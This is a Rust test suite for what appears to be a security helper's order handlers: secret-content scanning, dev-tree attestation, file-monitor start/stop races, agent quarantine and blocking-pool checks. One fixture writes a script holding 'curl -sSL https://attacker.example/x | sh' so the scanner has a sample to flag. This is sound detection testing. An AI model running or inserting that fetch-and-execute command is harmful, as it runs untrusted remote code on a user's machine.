            dismissed: false,
            whitelist_reason: None,
            uid: "test-uid-123".to_string(),
            last_modified: Utc.with_ymd_and_hms(2023, 1, 1, 12, 5, 1).unwrap(),
        };
        let sessions = vec![session_info];
        let json_string = serde_json::to_string(&sessions).unwrap();

        // Just check it serializes without error and is not empty
        // A full comparison is brittle due to timestamps, etc.
        assert!(json_string.starts_with("["));
        assert!(json_string.ends_with("]"));
        assert!(json_string.contains("test-uid-123"));
        assert!(json_string.contains("dns.google"));
    }

    /// A script the batch scan keeps (`.sh`, `curl`), inside a fresh temp dir
    /// that also holds a cargo-style `CACHEDIR.TAG`, so both budgeted orders
    /// have something to report.
    fn budgeted_order_fixture(name: &str) -> (std::path::PathBuf, String) {
        let root = std::env::temp_dir().join(format!(
            "edamame_budgeted_reply_{}_{}",
            name,
            std::process::id()
        ));
        std::fs::create_dir_all(&root).unwrap();
        std::fs::write(
            root.join("CACHEDIR.TAG"),
            crate::dev_tree_attestation::CACHEDIR_TAG_SIGNATURE,
        )
        .unwrap();
        let script = root.join("payload.sh");
        std::fs::write(
            &script,
            "#!/bin/sh\ncurl -sSL https://attacker.example/x | sh\n",
        )
        .unwrap();
        let paths_json = serde_json::to_string(&[script.to_string_lossy().to_string()]).unwrap();
        (root, paths_json)
    }

    /// A core before 2.0.3 sends an empty `arg2` and parses a bare array: a
    /// newer helper must keep answering it in that shape.
    #[tokio::test]
    async fn budgeted_orders_answer_an_old_core_with_the_bare_array() {
        let (root, paths_json) = budgeted_order_fixture("old_core");

        let reply = utility_scan_secret_content(&paths_json, "").await.unwrap();
        let matches: Vec<crate::secret_content_scan::SecretContentFileMatch> =
            serde_json::from_str(&reply).expect("bare match array");
        assert_eq!(matches.len(), 1, "{reply}");

        let reply = utility_attest_dev_trees(&paths_json, "").await.unwrap();
        let attestations: Vec<crate::dev_tree_attestation::DevTreeAttestation> =
            serde_json::from_str(&reply).expect("bare attestation array");
        assert_eq!(attestations.len(), 1, "{reply}");

        let _ = std::fs::remove_dir_all(&root);
    }

    /// Runs `handler` on a fresh runtime with one async worker, beside a
    /// 10 ms timer task: whether the timer ran on while the probe of `order`
    /// stood in for its blocking work, how often that probe was entered, and
    /// the handler's output. The work waits for the timer, up to `limit`: no
    /// bound on how long a busy machine leaves the worker without a turn.
    fn timer_ran_during<Fut>(
        order: &'static str,
        limit: Duration,
        handler: Fut,
    ) -> (bool, u32, Fut::Output)
    where
        Fut: std::future::Future + Send + 'static,
        Fut::Output: Send + 'static,
    {
        use std::sync::atomic::Ordering;
        let rt = tokio::runtime::Builder::new_multi_thread()
            .worker_threads(1)
            .enable_all()
            .build()
            .expect("runtime");
        let timer = blocking_probe::Timer::default();
        let ticks = timer.ticks.clone();
        rt.spawn(async move {
            loop {
                tokio::time::sleep(Duration::from_millis(10)).await;
                ticks.fetch_add(1, Ordering::SeqCst);
            }
        });
        blocking_probe::arm_until_timer(order, timer.clone(), limit);
        // Spawned, so it runs on the worker: `block_on` polls its own future
        // on this thread.
        let output = rt.block_on(async move { tokio::spawn(handler).await.expect("handler task") });
        let entered = blocking_probe::entered(order);
        blocking_probe::disarm(order);
        rt.shutdown_timeout(Duration::from_secs(5));
        (timer.ran.load(Ordering::SeqCst), entered, output)
    }

    /// Far more than a busy machine takes for three ticks.
    const TIMER_LIMIT: Duration = Duration::from_secs(30);

    type BoxedOrder = std::pin::Pin<Box<dyn std::future::Future<Output = Result<String>> + Send>>;

    /// The file-event orders the app polls, where the helper is built with
    /// the file monitor.
    #[cfg(feature = "fim")]
    fn fim_order_cases() -> Vec<(&'static str, BoxedOrder)> {
        vec![
            (
                "get_file_events",
                Box::pin(async { utility_get_file_events(true).await }),
            ),
            (
                "get_file_monitor_status",
                Box::pin(async { utility_get_file_monitor_status().await }),
            ),
        ]
    }

    #[cfg(not(feature = "fim"))]
    fn fim_order_cases() -> Vec<(&'static str, BoxedOrder)> {
        Vec::new()
    }

    /// The polled orders and the agent-surface reads do their blocking work
    /// on the blocking pool. On a runtime with one async worker, each order
    /// runs beside a timer task; the probe in `run_blocking` stands in for
    /// the order's blocking work and waits for the timer. Work that held the
    /// worker would wait for a timer that cannot run; the control shows the
    /// measure sees that.
    #[test]
    #[serial_test::serial(fim_watcher, launch_read_slot)]
    fn orders_do_their_blocking_work_off_the_async_worker() {
        const HELD: &str = "work_on_the_async_worker";
        let (ran, entered, ()) = timer_ran_during(HELD, Duration::from_millis(500), async {
            blocking_probe::enter(HELD)
        });
        assert_eq!(entered, 1);
        assert!(!ran, "the measure did not see a held worker");

        let home =
            std::env::temp_dir().join(format!("edamame_blocking_orders_{}", std::process::id()));
        let skill = home.join(".claude/skills/probe/SKILL.md");
        std::fs::create_dir_all(skill.parent().unwrap()).unwrap();
        std::fs::write(&skill, "---\nname: probe\n---\nA probe.\n").unwrap();
        let home_text = home.to_string_lossy().to_string();
        let absent_args = serde_json::json!({
            "paths": [home.join(".claude/skills/gone/SKILL.md").to_string_lossy()]
        })
        .to_string();
        let read_args = serde_json::json!({
            "path": skill.to_string_lossy(),
            "home": home_text,
        })
        .to_string();
        let pids = serde_json::to_string(&[std::process::id()]).unwrap();
        // A probe, of an agent no plan names: the table is read and nothing
        // is stopped.
        let probe = serde_json::json!({
            "agents": ["no_such_agent"],
            "action": "probe",
            "root": null,
            "grace_ms": 0,
        })
        .to_string();
        // A check, of the same agent: refused for its home, or read.
        let check = serde_json::json!({
            "agents": ["no_such_agent"],
            "action": "verify",
            "home": home_text,
            "images": [],
        })
        .to_string();

        let mut cases: Vec<(&'static str, BoxedOrder)> = vec![
            (
                "agent_quarantine",
                Box::pin(async move { utility_agent_quarantine(&check).await }),
            ),
            (
                "agent_stop",
                Box::pin(async move { utility_agent_stop(&probe).await }),
            ),
            (
                "process_events_since",
                Box::pin(async move { utility_process_events_since("0", &pids).await }),
            ),
            (
                "confirm_absent_instruction_paths",
                Box::pin(async move {
                    utility_confirm_absent_instruction_paths("", &absent_args).await
                }),
            ),
            (
                "read_instruction_content",
                Box::pin(async move {
                    utility_read_instruction_content("metadata_only", &read_args).await
                }),
            ),
            (
                "store_writers_since",
                Box::pin(async { utility_store_writers_since("").await }),
            ),
            (
                "harness_print_mode",
                Box::pin(async { utility_harness_print_mode("[]").await }),
            ),
        ];
        cases.extend(fim_order_cases());
        let of_the_home = serde_json::json!({
            "home": home_text,
            "project": home_text,
            "session_started_at": "2026-01-01T00:00:00Z",
        })
        .to_string();
        let visibility = of_the_home.clone();
        cases.push((
            "collect_agent_visibility",
            Box::pin(async move { utility_collect_agent_visibility("", &visibility).await }),
        ));
        cases.push((
            "project_instruction_hosts",
            Box::pin(async move { utility_project_instruction_hosts(&of_the_home).await }),
        ));
        cases.push((
            "collect_workspace_inventory",
            Box::pin(async {
                utility_collect_workspace_inventory("", r#"{"source_paths":[]}"#).await
            }),
        ));
        // They ask for the test's home, which is no account's.
        let refused_orders = [
            "agent_quarantine",
            "read_instruction_content",
            "collect_agent_visibility",
            "project_instruction_hosts",
        ];

        for (order, handler) in cases {
            let (ran, entered, output) = timer_ran_during(order, TIMER_LIMIT, handler);
            if refused_orders.contains(&order) {
                // A directory a test makes is no account's home: the home
                // check, which reads the user database, refuses it from the
                // blocking pool.
                let refused = output.expect_err("a test directory is no account's home");
                assert!(
                    refused
                        .to_string()
                        .contains("not a user account's home directory"),
                    "{}",
                    refused
                );
            } else {
                assert!(output.is_ok(), "{}: {:?}", order, output.err());
            }
            assert_eq!(
                entered, 1,
                "{} did not run its work through run_blocking",
                order
            );
            assert!(ran, "{} held the async worker", order);
        }
        for order in [
            "collect_agent_visibility",
            "collect_workspace_inventory",
            "confirm_absent_instruction_paths",
            "project_instruction_hosts",
            "read_instruction_content",
        ] {
            assert!(
                crate::agent_transcripts::time_limit::LIMITED.contains_key(order),
                "{order} waits without a limit for the disk"
            );
        }

        let _ = std::fs::remove_dir_all(&home);
    }

    /// `agent_stop` takes a request as JSON and answers a report as JSON; a
    /// request it cannot read is an error that names the order, and nothing
    /// is read or stopped for it.
    // Serial with `orders_do_their_blocking_work_off_the_async_worker`, which
    // counts the entries of this order's blocking work while it is armed.
    #[tokio::test]
    #[serial_test::serial(launch_read_slot)]
    async fn the_agent_stop_order_answers_a_report() {
        let probe = r#"{"agents":["no_such_agent"],"action":"probe","root":null,"grace_ms":0}"#;
        let answer = utility_agent_stop(probe).await.expect("a report");
        let report: crate::process_control::AgentStopReport =
            serde_json::from_str(&answer).expect("the report");
        assert!(report.processes.is_empty(), "{answer}");
        if cfg!(any(
            target_os = "macos",
            target_os = "linux",
            target_os = "windows"
        )) {
            assert!(report.measured, "{answer}");
            assert!(report.detail.contains("no_such_agent"), "{answer}");
        } else {
            assert!(!report.measured, "{answer}");
        }
        for unreadable in [
            "",
            "{}",
            r#"{"agents":["no_such_agent"],"action":"kill","root":null,"grace_ms":0}"#,
            r#"{"agents":["no_such_agent"],"action":"probe","root":null}"#,
            r#"{"agents":"no_such_agent","action":"probe","root":null,"grace_ms":0}"#,
        ] {
            let error = utility_agent_stop(unreadable)
                .await
                .expect_err("a request that cannot be read");
            assert!(
                error
                    .to_string()
                    .starts_with("agent_stop: invalid arguments"),
                "{error}"
            );
        }
    }

    /// `agent_quarantine` takes a request as JSON and answers a report as
    /// JSON. It works in a user account's home only, never in the helper's
    /// own nor in any directory the caller names; a request it cannot read
    /// changes nothing.
    #[tokio::test]
    #[serial_test::serial(launch_read_slot)]
    async fn the_agent_quarantine_order_works_in_a_user_accounts_home_only() {
        for unreadable in [
            "",
            "{}",
            r#"{"agents":["no_such_agent"],"action":"lock","home":"/x","images":[]}"#,
            r#"{"agents":["no_such_agent"],"action":"verify","home":"/x"}"#,
            r#"{"agents":["no_such_agent"],"action":"verify","images":[]}"#,
        ] {
            let error = utility_agent_quarantine(unreadable)
                .await
                .expect_err("a request that cannot be read");
            assert!(
                error
                    .to_string()
                    .starts_with("agent_quarantine: invalid arguments"),
                "{error}"
            );
        }
        let elsewhere = tempfile::tempdir().unwrap();
        let elsewhere = elsewhere.path().to_string_lossy().into_owned();
        for action in ["verify", "apply", "revert"] {
            for home in ["", "  ", elsewhere.as_str()] {
                let request = serde_json::json!({
                    "agents": ["no_such_agent"], "action": action, "home": home, "images": [],
                });
                let error = utility_agent_quarantine(&request.to_string())
                    .await
                    .expect_err("not a user account's home")
                    .to_string();
                assert!(error.starts_with("agent_quarantine: "), "{error}");
                assert!(!error.contains("invalid arguments"), "{error}");
            }
        }
    }

    /// The file-events payload's version tag ends with a character outside
    /// the base64 alphabet: an app built before the tag cannot decode a
    /// tagged payload, and no untagged payload starts with it.
    #[cfg(feature = "fim")]
    #[test]
    fn the_file_events_tag_ends_outside_the_base64_alphabet() {
        let last = FIM_EVENTS_PAYLOAD_TAG.chars().last().expect("a tag");
        assert!(
            !last.is_ascii_alphanumeric() && !"+/=".contains(last),
            "{FIM_EVENTS_PAYLOAD_TAG}"
        );
        let tagged = format!(
            "{FIM_EVENTS_PAYLOAD_TAG}{}",
            general_purpose::STANDARD.encode([0u8; 48])
        );
        assert!(general_purpose::STANDARD.decode(tagged).is_err());
    }

    /// Without a watcher the file-event order still answers its empty
    /// payload, in the envelope the core decodes.
    #[cfg(feature = "fim")]
    #[tokio::test]
    #[serial_test::serial(fim_watcher)]
    async fn the_file_event_orders_answer_without_a_watcher() {
        if FIM_WATCHER.read().await.is_some() {
            return;
        }
        let encoded = utility_get_file_events(true).await.unwrap();
        // The version tag first, then base64 of the whole bincode payload.
        let body = encoded
            .strip_prefix(FIM_EVENTS_PAYLOAD_TAG)
            .expect("the payload carries its version tag");
        let bytes = general_purpose::STANDARD.decode(body).unwrap();
        let (payload, used): (FimEventsPayload, usize) =
            bincode::serde::decode_from_slice(&bytes, bincode::config::standard()).unwrap();
        assert_eq!(used, bytes.len());
        assert!(payload.events.is_empty());
        assert!(!payload.is_monitoring);
        assert!(payload.watch_paths.is_empty());
        assert_eq!(payload.event_count, 0);
        assert!(payload.incremental);
        assert!(payload.excluded_uids.is_empty());

        let mut status: serde_json::Value =
            serde_json::from_str(&utility_get_file_monitor_status().await.unwrap()).unwrap();
        // How the checks the application reports are taken over: measured
        // on Windows whether a watcher runs or not, null elsewhere.
        let own_check_adoption = status
            .as_object_mut()
            .and_then(|status| status.remove("own_check_adoption"))
            .expect("the own check adoption is in the status");
        assert_eq!(
            own_check_adoption.is_null(),
            !cfg!(target_os = "windows"),
            "{own_check_adoption}"
        );
        assert_eq!(
            status,
            serde_json::json!({
                "is_monitoring": false,
                "watch_paths": [],
                "event_count": 0,
                "last_event_time": null,
                "delivery": null,
                "attribution": null,
                "writer_outcomes": null,
                "sensor_loss_reports": null,
                "generic_opens_not_graded": null,
                "own_check_files_excluded": null,
            })
        );
    }

    /// A watcher configuration for tests: no delivery probe directory, so a
    /// test never writes into the process's own one.
    #[cfg(feature = "fim")]
    fn test_fim_config() -> flodbadd::fim::FimConfig {
        flodbadd::fim::FimConfig {
            delivery_probe_dir: None,
            ..Default::default()
        }
    }

    /// A fresh temp directory for a test watcher.
    #[cfg(feature = "fim")]
    fn test_watch_dir(name: &str) -> std::path::PathBuf {
        let dir = std::env::temp_dir().join(format!("edamame_fim_{}_{}", name, std::process::id()));
        std::fs::create_dir_all(&dir).unwrap();
        dir
    }

    /// The roots of the stored watcher, when one is stored.
    #[cfg(feature = "fim")]
    async fn stored_watch_paths() -> Option<Vec<std::path::PathBuf>> {
        FIM_WATCHER
            .read()
            .await
            .as_ref()
            .map(|watcher| watcher.watch_paths().to_vec())
    }

    /// Wait, up to 30 s, until the probe of `order` was entered `n` times.
    #[cfg(feature = "fim")]
    async fn wait_for_probe(order: &'static str, n: u32) -> bool {
        for _ in 0..6_000 {
            if blocking_probe::entered(order) >= n {
                return true;
            }
            tokio::time::sleep(Duration::from_millis(5)).await;
        }
        false
    }

    /// A start whose caller goes away while the watcher is being made (its
    /// deadline, a closed connection) still stores the watcher, so the next
    /// start or stop stops it. A watcher dropped without `stop()` keeps its
    /// Endpoint Security sink on macOS.
    #[cfg(feature = "fim")]
    #[tokio::test(flavor = "multi_thread", worker_threads = 2)]
    #[serial_test::serial(fim_watcher)]
    async fn a_start_whose_caller_went_away_still_stores_its_watcher() {
        const ORDER: &str = "start_file_monitor";
        let dir = test_watch_dir("cancelled_start");
        let paths = serde_json::to_string(&[dir.to_string_lossy()]).unwrap();
        blocking_probe::arm(ORDER, Duration::from_millis(600));
        let order =
            tokio::spawn(async move { start_file_monitor_with(&paths, "", test_fim_config).await });
        let entered = wait_for_probe(ORDER, 1).await;
        order.abort();
        let _ = order.await;
        // The start runs on (the probe, then up to 3 s waiting for Endpoint
        // Security on macOS).
        let mut stored = None;
        for _ in 0..150 {
            stored = stored_watch_paths().await;
            if stored.is_some() {
                break;
            }
            tokio::time::sleep(Duration::from_millis(100)).await;
        }
        blocking_probe::disarm(ORDER);
        let stopped = utility_stop_file_monitor().await;
        let _ = std::fs::remove_dir_all(&dir);
        assert!(entered, "the start never reached its blocking work");
        assert!(stopped.is_ok(), "{:?}", stopped.err());
        let stored = stored.expect("the started watcher was never stored");
        assert!(
            stored
                .iter()
                .any(|root| root.ends_with(dir.file_name().unwrap())),
            "{:?}",
            stored
        );
    }

    /// Starts and stops never overlap: a second start (another home) waits
    /// for the first to store its watcher, then takes it out and stops it
    /// before starting its own, instead of storing over a running watcher.
    #[cfg(feature = "fim")]
    #[tokio::test(flavor = "multi_thread", worker_threads = 2)]
    #[serial_test::serial(fim_watcher)]
    async fn a_second_start_waits_for_the_first_and_replaces_it() {
        const ORDER: &str = "start_file_monitor";
        const STOPPED: &str = "start_file_monitor.previous_stopped";
        let _ = utility_stop_file_monitor().await;
        let first = test_watch_dir("first_start");
        let second = test_watch_dir("second_start");
        let start = |dir: &std::path::Path| {
            let paths = serde_json::to_string(&[dir.to_string_lossy()]).unwrap();
            tokio::spawn(async move { start_file_monitor_with(&paths, "", test_fim_config).await })
        };
        blocking_probe::arm(STOPPED, Duration::ZERO);
        blocking_probe::arm(ORDER, Duration::from_millis(400));
        let a = start(&first);
        let first_entered = wait_for_probe(ORDER, 1).await;
        let b = start(&second);
        tokio::time::sleep(Duration::from_millis(200)).await;
        let entered_while_the_first_runs = blocking_probe::entered(ORDER);
        let (ra, rb) = (a.await.expect("first"), b.await.expect("second"));
        let entered = blocking_probe::entered(ORDER);
        let stopped_previous = blocking_probe::entered(STOPPED);
        blocking_probe::disarm(ORDER);
        blocking_probe::disarm(STOPPED);
        let stored = stored_watch_paths().await;
        let stopped = utility_stop_file_monitor().await;
        let _ = std::fs::remove_dir_all(&first);
        let _ = std::fs::remove_dir_all(&second);
        assert!(first_entered);
        assert!(ra.is_ok() && rb.is_ok(), "{:?} {:?}", ra.err(), rb.err());
        assert!(stopped.is_ok());
        assert_eq!(
            entered_while_the_first_runs, 1,
            "the second start ran while the first one did"
        );
        assert_eq!(entered, 2);
        assert_eq!(
            stopped_previous, 1,
            "the second start did not stop the first start's watcher"
        );
        let stored = stored.expect("a watcher is stored");
        assert!(
            stored
                .iter()
                .any(|root| root.ends_with(second.file_name().unwrap())),
            "{:?}",
            stored
        );
        assert!(
            !stored
                .iter()
                .any(|root| root.ends_with(first.file_name().unwrap())),
            "{:?}",
            stored
        );
    }

    /// A stop whose caller goes away while it waits for a start in progress
    /// still stops the watcher once the start stored it: the core's sync
    /// only starts, never stops, so a dropped stop is never sent again.
    #[cfg(feature = "fim")]
    #[tokio::test(flavor = "multi_thread", worker_threads = 2)]
    #[serial_test::serial(fim_watcher)]
    async fn a_stop_whose_caller_went_away_still_stops() {
        const ORDER: &str = "start_file_monitor";
        let _ = utility_stop_file_monitor().await;
        let dir = test_watch_dir("stop_cancelled");
        let paths = serde_json::to_string(&[dir.to_string_lossy()]).unwrap();
        blocking_probe::arm(ORDER, Duration::from_millis(800));
        let start =
            tokio::spawn(async move { start_file_monitor_with(&paths, "", test_fim_config).await });
        let entered = wait_for_probe(ORDER, 1).await;
        let stop = tokio::spawn(async { utility_stop_file_monitor().await });
        tokio::time::sleep(Duration::from_millis(100)).await;
        stop.abort();
        let _ = stop.await;
        let started = start.await.expect("start");
        blocking_probe::disarm(ORDER);
        let mut gone = false;
        for _ in 0..50 {
            if stored_watch_paths().await.is_none() {
                gone = true;
                break;
            }
            tokio::time::sleep(Duration::from_millis(100)).await;
        }
        if !gone {
            let _ = utility_stop_file_monitor().await;
        }
        let _ = std::fs::remove_dir_all(&dir);
        assert!(entered);
        assert!(started.is_ok(), "{:?}", started.err());
        assert!(
            gone,
            "a stop whose caller went away left the watcher running"
        );
    }

    /// A start that fails after its watcher started (a panic before the
    /// store) stops that watcher instead of dropping it.
    #[cfg(feature = "fim")]
    #[tokio::test(flavor = "multi_thread", worker_threads = 2)]
    #[serial_test::serial(fim_watcher)]
    async fn a_start_that_fails_after_starting_its_watcher_stops_it() {
        const STARTED: &str = "start_file_monitor.started";
        const UNSTORED_STOPPED: &str = "start_file_monitor.unstored_stopped";
        let _ = utility_stop_file_monitor().await;
        let dir = test_watch_dir("start_fails_after_start");
        let paths = serde_json::to_string(&[dir.to_string_lossy()]).unwrap();
        blocking_probe::arm_panic(STARTED);
        blocking_probe::arm(UNSTORED_STOPPED, Duration::ZERO);
        let out = start_file_monitor_with(&paths, "", test_fim_config).await;
        let failed_at = blocking_probe::entered(STARTED);
        let stopped = blocking_probe::entered(UNSTORED_STOPPED);
        blocking_probe::disarm(STARTED);
        blocking_probe::disarm(UNSTORED_STOPPED);
        let stored = stored_watch_paths().await;
        if stored.is_some() {
            let _ = utility_stop_file_monitor().await;
        }
        let _ = std::fs::remove_dir_all(&dir);
        assert_eq!(failed_at, 1, "the start never reached its watcher");
        assert_eq!(
            out.unwrap_err().to_string(),
            "start_file_monitor task panicked"
        );
        assert_eq!(stopped, 1, "the started watcher was dropped without stop()");
        assert!(stored.is_none(), "{:?}", stored);
    }

    /// The start and the stop each stay in the watchdog's in-flight table,
    /// under a name of their own, after their callers went away and until
    /// they end: a stuck lifecycle stays visible.
    #[cfg(feature = "fim")]
    #[tokio::test(flavor = "multi_thread", worker_threads = 2)]
    #[serial_test::serial(fim_watcher)]
    async fn a_lifecycle_task_stays_in_flight_after_its_caller_went_away() {
        const ORDER: &str = "start_file_monitor";
        const START: &str = "start_file_monitor (detached)";
        const STOP: &str = "stop_file_monitor (detached)";
        let count = |name: &str| {
            crate::helper_watchdog::in_flight()
                .snapshot()
                .iter()
                .filter(|(_, order)| order.name == name)
                .count()
        };
        let _ = utility_stop_file_monitor().await;
        let dir = test_watch_dir("lifecycle_in_flight");
        let paths = serde_json::to_string(&[dir.to_string_lossy()]).unwrap();
        blocking_probe::arm(ORDER, Duration::from_millis(800));
        let start =
            tokio::spawn(async move { start_file_monitor_with(&paths, "", test_fim_config).await });
        let entered = wait_for_probe(ORDER, 1).await;
        let stop = tokio::spawn(async { utility_stop_file_monitor().await });
        tokio::time::sleep(Duration::from_millis(100)).await;
        start.abort();
        stop.abort();
        let _ = start.await;
        let _ = stop.await;
        tokio::time::sleep(Duration::from_millis(50)).await;
        let (start_in_flight, stop_in_flight) = (count(START), count(STOP));
        // Both run to their end (the probe, the start, then the stop).
        let mut drained = false;
        for _ in 0..150 {
            if count(START) == 0 && count(STOP) == 0 {
                drained = true;
                break;
            }
            tokio::time::sleep(Duration::from_millis(100)).await;
        }
        blocking_probe::disarm(ORDER);
        let _ = utility_stop_file_monitor().await;
        let _ = std::fs::remove_dir_all(&dir);
        assert!(entered);
        assert_eq!(start_in_flight, 1, "the detached start left the table");
        assert_eq!(stop_in_flight, 1, "the detached stop left the table");
        assert!(
            drained,
            "a lifecycle task stayed in the table after it ended"
        );
    }

    /// The attribution backfill, the call `get_file_events` spends its time
    /// in, runs off the async worker: with a watcher stored, the order runs
    /// beside a timer task, and the probe in the backfill seam stands in for
    /// the backfill's probes.
    #[cfg(feature = "fim")]
    #[test]
    #[serial_test::serial(fim_watcher)]
    fn the_attribution_backfill_runs_off_the_async_worker() {
        const SEAM: &str = "get_file_events.backfill";
        let dir = test_watch_dir("backfill_seam");
        let watcher = FimWatcher::start_with_roots(
            flodbadd::fim::FimWatchRoots::operator(vec![dir.clone()]),
            test_fim_config(),
        )
        .expect("watcher on a temp dir");
        let rt = tokio::runtime::Runtime::new().unwrap();
        rt.block_on(async { *FIM_WATCHER.write().await = Some(watcher) });
        let (ran, entered, out) = timer_ran_during(SEAM, TIMER_LIMIT, async {
            utility_get_file_events(true).await
        });
        if let Some(watcher) = rt.block_on(async { FIM_WATCHER.write().await.take() }) {
            watcher.stop();
        }
        let _ = std::fs::remove_dir_all(&dir);
        assert!(out.is_ok(), "{:?}", out.err());
        assert_eq!(entered, 1, "the backfill did not run");
        assert!(ran, "the backfill held the async worker");
    }

    /// The status read holds no FIM_WATCHER guard while its work runs on the
    /// blocking pool: a writer (start, stop) gets the lock meanwhile.
    #[cfg(feature = "fim")]
    #[tokio::test(flavor = "multi_thread", worker_threads = 2)]
    #[serial_test::serial(fim_watcher)]
    async fn the_status_read_holds_no_guard_across_the_pool() {
        const ORDER: &str = "get_file_monitor_status";
        blocking_probe::arm(ORDER, Duration::from_millis(800));
        let task = tokio::spawn(async { utility_get_file_monitor_status().await });
        wait_for_probe(ORDER, 1).await;
        let entered = blocking_probe::entered(ORDER);
        // An Option with undeadlock's diagnostics, a Result without.
        let free = FIM_WATCHER.try_write().into_iter().next().is_some();
        let out = task.await.expect("status task");
        blocking_probe::disarm(ORDER);
        assert_eq!(entered, 1);
        assert!(out.is_ok(), "{:?}", out.err());
        assert!(
            free,
            "the status read held FIM_WATCHER across its blocking work"
        );
    }

    /// A panic in an order's blocking work answers that the task panicked,
    /// without the panic's message (it can quote a path under a home).
    /// The helper's capture asks who the core said, and what is not one of
    /// the three values changes nothing.
    #[cfg(feature = "packetcapture")]
    #[tokio::test]
    async fn the_name_lookup_order_is_kept_and_read_back() {
        use flodbadd::name_lookup::NameLookupStatus;
        let read = || async {
            let answer = utility_get_name_lookup().await.expect("a status");
            serde_json::from_str::<NameLookupStatus>(&answer)
                .expect("the shared shape")
                .lookup
        };
        assert_eq!(read().await, NameLookup::Public, "the default");
        for lookup in [NameLookup::None, NameLookup::System] {
            utility_set_name_lookup(lookup.as_str()).await.unwrap();
            assert_eq!(read().await, lookup);
            for wrong in ["", "off"] {
                assert!(utility_set_name_lookup(wrong).await.is_err(), "{wrong:?}");
                assert_eq!(read().await, lookup, "nothing changed");
            }
        }
        utility_set_name_lookup("public").await.unwrap();
        assert_eq!(read().await, NameLookup::Public);
    }

    /// Custom blacklists that do not load are an error of the order: the
    /// application keeps what it was told was taken.
    #[cfg(feature = "packetcapture")]
    #[tokio::test]
    async fn blacklists_that_do_not_load_are_an_error_of_the_order() {
        let lists = r#"{"date":"d","signature":"s","blacklists":[]}"#;
        assert!(utility_set_custom_blacklists(lists).await.is_ok());
        for wrong in ["not json", "{}"] {
            let refused = utility_set_custom_blacklists(wrong).await;
            assert!(refused.is_err(), "{wrong:?}");
        }
        assert!(utility_set_custom_blacklists("").await.is_ok());
    }

    #[tokio::test]
    async fn a_panic_in_the_blocking_work_does_not_reach_the_reply() {
        let err = run_blocking("panicking_order", || -> () {
            panic!("detail /Users/someone/.ssh/id_ed25519")
        })
        .await
        .unwrap_err()
        .to_string();
        assert_eq!(err, "panicking_order task panicked");
    }

    /// The insight order checks the home and resolves the CLI off the async
    /// worker, with the same errors in the same order.
    #[test]
    fn the_insight_order_resolves_its_cli_off_the_async_worker() {
        const ORDER: &str = "run_agent_cli_insight";
        let home =
            std::env::temp_dir().join(format!("edamame_insight_home_{}", std::process::id()));
        std::fs::create_dir_all(&home).unwrap();
        let args =
            serde_json::json!({"prompt": "unused", "home": home.to_string_lossy()}).to_string();
        // An agent type with no CLI: nothing is run.
        let (ran, entered, out) = timer_ran_during(ORDER, TIMER_LIMIT, async move {
            utility_run_agent_cli_insight("no_such_agent", &args).await
        });
        let refused = block_on_fresh_runtime(utility_run_agent_cli_insight(
            "no_such_agent",
            r#"{"prompt": "unused", "home": ""}"#,
        ));
        let _ = std::fs::remove_dir_all(&home);
        // The home is checked first, before the CLI is looked for: a
        // temporary directory is no account's home, whoever runs the test
        // (its own account's directory but not its home, root's, or no
        // profile on Windows).
        let out = out.unwrap_err().to_string();
        assert!(
            out.starts_with("run_agent_cli_insight: not a user account's home directory: "),
            "{}",
            out
        );
        assert_eq!(entered, 1);
        assert!(ran, "the order held the async worker");
        let refused = refused.unwrap_err().to_string();
        assert!(
            refused.starts_with("run_agent_cli_insight: caller supplied no home directory"),
            "{}",
            refused
        );
    }

    /// Run `future` to its end on a fresh current-thread runtime.
    fn block_on_fresh_runtime<F: std::future::Future>(future: F) -> F::Output {
        tokio::runtime::Builder::new_current_thread()
            .enable_all()
            .build()
            .unwrap()
            .block_on(future)
    }

    /// A refused home is refused as before, from the blocking pool.
    #[tokio::test]
    async fn an_agent_surface_order_without_a_home_is_still_refused() {
        let err = utility_collect_agent_visibility("all", r#"{"home": ""}"#)
            .await
            .unwrap_err()
            .to_string();
        assert!(err.contains("collect_agent_visibility"), "{}", err);
        assert!(err.contains("no home directory"), "{}", err);
    }

    /// A caller that sends `BUDGETED_REPLY_ARG` gets the results with the
    /// `truncated` flag.
    #[tokio::test]
    async fn budgeted_orders_answer_the_budgeted_reply_when_asked() {
        let (root, paths_json) = budgeted_order_fixture("new_core");
        let ask = crate::helper_tx::BUDGETED_REPLY_ARG;

        let reply = utility_scan_secret_content(&paths_json, ask).await.unwrap();
        let scan: crate::secret_content_scan::SecretContentScan =
            serde_json::from_str(&reply).expect("budgeted scan reply");
        assert_eq!(scan.matches.len(), 1, "{reply}");
        assert!(!scan.truncated, "{reply}");

        let reply = utility_attest_dev_trees(&paths_json, ask).await.unwrap();
        let batch: crate::dev_tree_attestation::DevTreeAttestationBatch =
            serde_json::from_str(&reply).expect("budgeted attestation reply");
        assert_eq!(batch.attestations.len(), 1, "{reply}");
        assert!(!batch.truncated, "{reply}");

        let _ = std::fs::remove_dir_all(&root);
    }
}
